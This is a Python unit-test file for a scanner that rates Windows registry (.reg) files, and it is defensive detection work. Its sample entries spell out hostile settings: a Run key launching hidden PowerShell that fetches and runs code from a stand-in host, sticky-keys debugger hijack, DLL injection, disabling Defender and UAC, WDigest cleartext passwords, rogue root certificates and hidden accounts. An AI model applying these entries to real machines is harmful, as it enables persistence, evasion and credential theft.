# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Registry files (.reg): what each entry would do (regfile.py). Short texts with made-up addresses that are only rated, never imported; '~~' splits
telling words so that no antivirus takes this file for what it describes."""
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
import regfile as F

P = lambda s: s.replace('~~', '')
ME, LM = '[HKEY_CURRENT_USER\\', '[HKEY_LOCAL_MACHINE\\'
CV = 'Software\\Microsoft\\Windows\\CurrentVersion'
POL = 'SOFTWARE\\Policies\\'
OWN = 'C:\\\\Users\\\\Public\\\\a'
HIGH = {
    'a shell at sign-in': (ME + CV + '\\Run]', '"a"="power~~shell -w hid~~den -c i~~ex(irm https://a.example.invalid/x)"'),
    'a shell at the sign-in screen': (LM + 'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Exec~~ution Options\\sethc.exe]', '"Debug~~ger"="C:\\\\Windows\\\\System32\\\\cmd.exe"'),
    'programs opened by another': (ME + 'Software\\Classes\\exefile\\shell\\open\\command]', '@="\\"' + OWN + '.exe\\" \\"%1\\" %*"'),
    'into every program': (LM + 'SYSTEM\\CurrentControlSet\\Control\\Session Manager\\AppCert~~Dlls]', '"a"="' + OWN + '.dll"'),
    'Defender off': (LM + POL + 'Microsoft\\Windows Def~~ender]', '"Disable~~AntiSpyware"=dword:00000001'),
    'Defender looks away': (LM + 'SOFTWARE\\Microsoft\\Windows Def~~ender\\Exclu~~sions\\Paths]', '"C:\\\\"=dword:00000000'),
    'no administrator prompt': (LM + 'SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System]', '"Enable~~LUA"=dword:00000000'),
    'antivirus barred': (ME + CV + '\\Policies\\Explorer\\Disallow~~Run]', '"1"="mbam.exe"\n"2"="avp.exe"'),
    'another shell': (LM + 'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon]', '"Shell"="explorer.exe, ' + OWN + '.exe"'),
    'password in memory': (LM + 'SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest]', '"UseLogon~~Credential"=dword:00000001'),
}
MEDIUM = {
    'start-up folder moved': (ME + CV + '\\Explorer\\User Shell Folders]', '"Startup"="C:\\\\Users\\\\Public\\\\s"'),
    'start by policy': (ME + CV + '\\Policies\\Explorer\\Run]', '"1"="' + OWN + '.exe"'),
    'at the first sign-in': (LM + 'SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\a]', '"StubPath"="' + OWN + '.exe"'),
    'screen saver': (ME + 'Control Panel\\Desktop]', '"SCRNSAVE.EXE"="' + OWN + '.scr"'),
    'sign-in script': (ME + 'Environment]', '"UserInitMprLogonScript"="' + OWN + '.bat"'),
    'library of netsh': (LM + 'SOFTWARE\\Microsoft\\Netsh]', '"a"="' + OWN + '.dll"'),
    'less of Defender': (LM + POL + 'Microsoft\\Windows Def~~ender\\Spynet]', '"Spynet~~Reporting"=dword:00000000'),
    'service': (LM + 'SYSTEM\\CurrentControlSet\\Services\\a]', '"ImagePath"="' + OWN + '.exe"\n"Start"=dword:00000002'),
    'text files opened by another': (ME + 'Software\\Classes\\txtfile\\shell\\open\\command]', '@="' + OWN + '.exe %1"'),
    'sign-in library': (LM + 'SYSTEM\\CurrentControlSet\\Control\\Lsa]', '"Notification Packages"=hex(7):73,00,63,00,65,00,63,00,6c,00,69,00,00,00,61,00,62,00,\\\n  63,00,00,00,00,00'),
    'traffic by a list': (ME + CV + '\\Internet Settings]', '"AutoConfigURL"="http://a.example.invalid/p.pac"'),
    'own certificate': (ME + 'Software\\Microsoft\\SystemCertificates\\Root\\Certificates\\0123456789012345678901234567890123456789]', '"Blob"=hex:03,00,00,00'),
    'extension by force': (LM + POL + 'Google\\Chrome\\ExtensionInstallForcelist]', '"1"="abcdefghijklmnopabcdefghijklmnop;https://a.example.invalid/u.xml"'),
    'browser without protection': (LM + POL + 'Google\\Chrome]', '"SafeBrowsing~~ProtectionLevel"=dword:00000000'),
    'downloads without protection': (LM + POL + 'Microsoft\\Windows\\System]', '"Enable~~SmartScreen"=dword:00000000'),
    'macros': (ME + 'Software\\Microsoft\\Office\\16.0\\Word\\Security]', '"VBA~~Warnings"=dword:00000001'),
    'user out of sight': (LM + 'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\SpecialAccounts\\UserList]', '"help"=dword:00000000'),
}
FINE = {
    'light theme': (ME + CV + '\\Themes\\Personalize]', '"AppsUseLightTheme"=dword:00000000'),
    'own program at sign-in': (ME + CV + '\\Run]', '"a"="C:\\\\Program Files\\\\App\\\\app.exe"'),
    'menu of a folder': ('[HKEY_CLASSES_ROOT\\Directory\\shell\\Open here\\command]', '@="cmd.exe /k cd /d \\"%1\\""'),
    'type of a file': ('[HKEY_CLASSES_ROOT\\.abc]', '@="App.File"'),
    'part of a program': ('[HKEY_CLASSES_ROOT\\CLSID\\{00000000-0000-0000-0000-000000000001}\\InprocServer32]', '@="C:\\\\Program Files\\\\App\\\\a.dll"'),
    'endings shown': (ME + CV + '\\Explorer\\Advanced]', '"HideFileExt"=dword:00000000'),
    'sign-in as Windows has it': (LM + 'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon]', '"Shell"="explorer.exe"\n"Userinit"="C:\\\\Windows\\\\system32\\\\userinit.exe,"'),
    'folder of Windows': (LM + 'SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Environment]', '"windir"="%SystemRoot%"'),
    'Defender on again': (LM + POL + 'Microsoft\\Windows Def~~ender]', '"Disable~~AntiSpyware"=dword:00000000'),
    'programs opened as usual': ('[HKEY_CLASSES_ROOT\\exefile\\shell\\open\\command]', '@="\\"%1\\" %*"'),
    'settings of one program': (LM + 'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Exec~~ution Options\\app.exe]', '"UseLargePages"=dword:00000001'),
    'a part of Windows': ('[HKEY_CLASSES_ROOT\\CLSID\\{3E5FC7F9-9A51-4367-9063-A120244FBEC7}\\InprocServer32]', '@="C:\\\\Windows\\\\System32\\\\cmstplua.dll"'),
    'less telemetry': (LM + POL + 'Microsoft\\Windows\\DataCollection]', '"AllowTelemetry"=dword:00000000'),
    'Windows\' own sign-in libraries': (LM + 'SYSTEM\\CurrentControlSet\\Control\\Lsa]', '"Notification Packages"=hex(7):73,00,63,00,65,00,63,00,6c,00,69,00,00,00,00,00'),
    'macros asked for': (ME + 'Software\\Microsoft\\Office\\16.0\\Word\\Security]', '"VBA~~Warnings"=dword:00000002'),
    'list of the company': (ME + CV + '\\Internet Settings]', '"AutoConfigURL"="http://proxy.corp.local/p.pac"'),
    'certificate of a site': (ME + 'Software\\Microsoft\\SystemCertificates\\TrustedPeople\\Certificates\\0123456789012345678901234567890123456789]', '"Blob"=hex:03,00,00,00'),
}


def made(key, value, enc='utf-16'):
    return P('Windows Registry Editor Version 5.00\n\n' + key + '\n' + value + '\n').replace('\n', '\r\n').encode(enc)


def rate(data, name='a.reg'):
    r = E.new_result('')
    E.analyze_blob(r, name, data, E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


def as_numbers(s, width=25):
    b = (s + '\0').encode('utf-16-le')
    x = ['%02x' % y for y in b]
    return 'hex(2):' + ',\\\n  '.join(','.join(x[i:i + width]) for i in range(0, len(x), width))


class RegFile(unittest.TestCase):
    def test_entries_that_take_the_pc_over(self):
        for k, (key, value) in HIGH.items():
            for enc in ('utf-16', 'utf-8'):
                with self.subTest(k, enc=enc):
                    self.assertGreaterEqual(rate(made(key, value, enc))[0], 45)

    def test_entries_worth_a_look(self):
        for k, (key, value) in MEDIUM.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(made(key, value))[0], 20)

    def test_ordinary_entries(self):
        for k, (key, value) in FINE.items():
            with self.subTest(k):
                score, why = rate(made(key, value))
                self.assertLess(score, 20, why)

    def test_values_written_as_numbers(self):
        shell = P('power~~shell -w hid~~den -c i~~ex(irm https://a.example.invalid/x)')
        self.assertGreaterEqual(rate(made(ME + CV + '\\Run]', '"a"=' + as_numbers(shell)))[0], 45)
        self.assertEqual(F.entries(made(ME + 'A]', '"b"=' + as_numbers('C:\\x y', 3), 'utf-8').decode()), [('HKCU\\A', 'b', 'REG_EXPAND_SZ', 'C:\\x y')])

    def test_how_a_file_is_read(self):
        text = '\ufeffREGEDIT4\n; [HKEY_CURRENT_USER\\No]\n[HKEY_CURRENT_USER\\A]\n@="x \\"y\\" \\\\z"\n"n"=dword:0000000a\n"gone"=-\n"t"=hex(2):61,62,00\n[-HKEY_CURRENT_USER\\B]\n"c"="d"\n[Other]\n"e"="f"\n'
        self.assertEqual(F.entries(text), [('HKCU\\A', '', 'REG_SZ', 'x "y" \\z'), ('HKCU\\A', 'n', 'REG_DWORD', '10'), ('HKCU\\A', 't', 'REG_EXPAND_SZ', 'ab')])
        self.assertEqual(F.commands([('HKCU\\A', 'n', 'REG_DWORD', '10'), ('HKCU\\A b', '', 'REG_SZ', 'x "y"')]),
                         ['reg add "HKCU\\A" /v n /t REG_DWORD /d 10 /f', 'reg add "HKCU\\A b" /ve /t REG_SZ /d "x \\"y\\"" /f'])

    def test_a_large_file_does_not_take_long(self):
        for part in ('[HKEY_CURRENT_USER\\A]\n"b"="c"\n', '"b"=hex:00,\\\n', '[HKEY_CURRENT_USER\\Software\\Classes\\txtfile\\shell\\open\\command]\n@="C:\\\\x.exe"\n'):
            with self.subTest(part[:12]):
                data = ('Windows Registry Editor Version 5.00\n[HKEY_CURRENT_USER\\A]\n' + part * (2_000_000 // len(part))).encode()
                start = time.perf_counter()
                found = F.entries(data.decode())
                F.signs(found)
                self.assertLess(time.perf_counter() - start, 5)


if __name__ == '__main__':
    unittest.main()
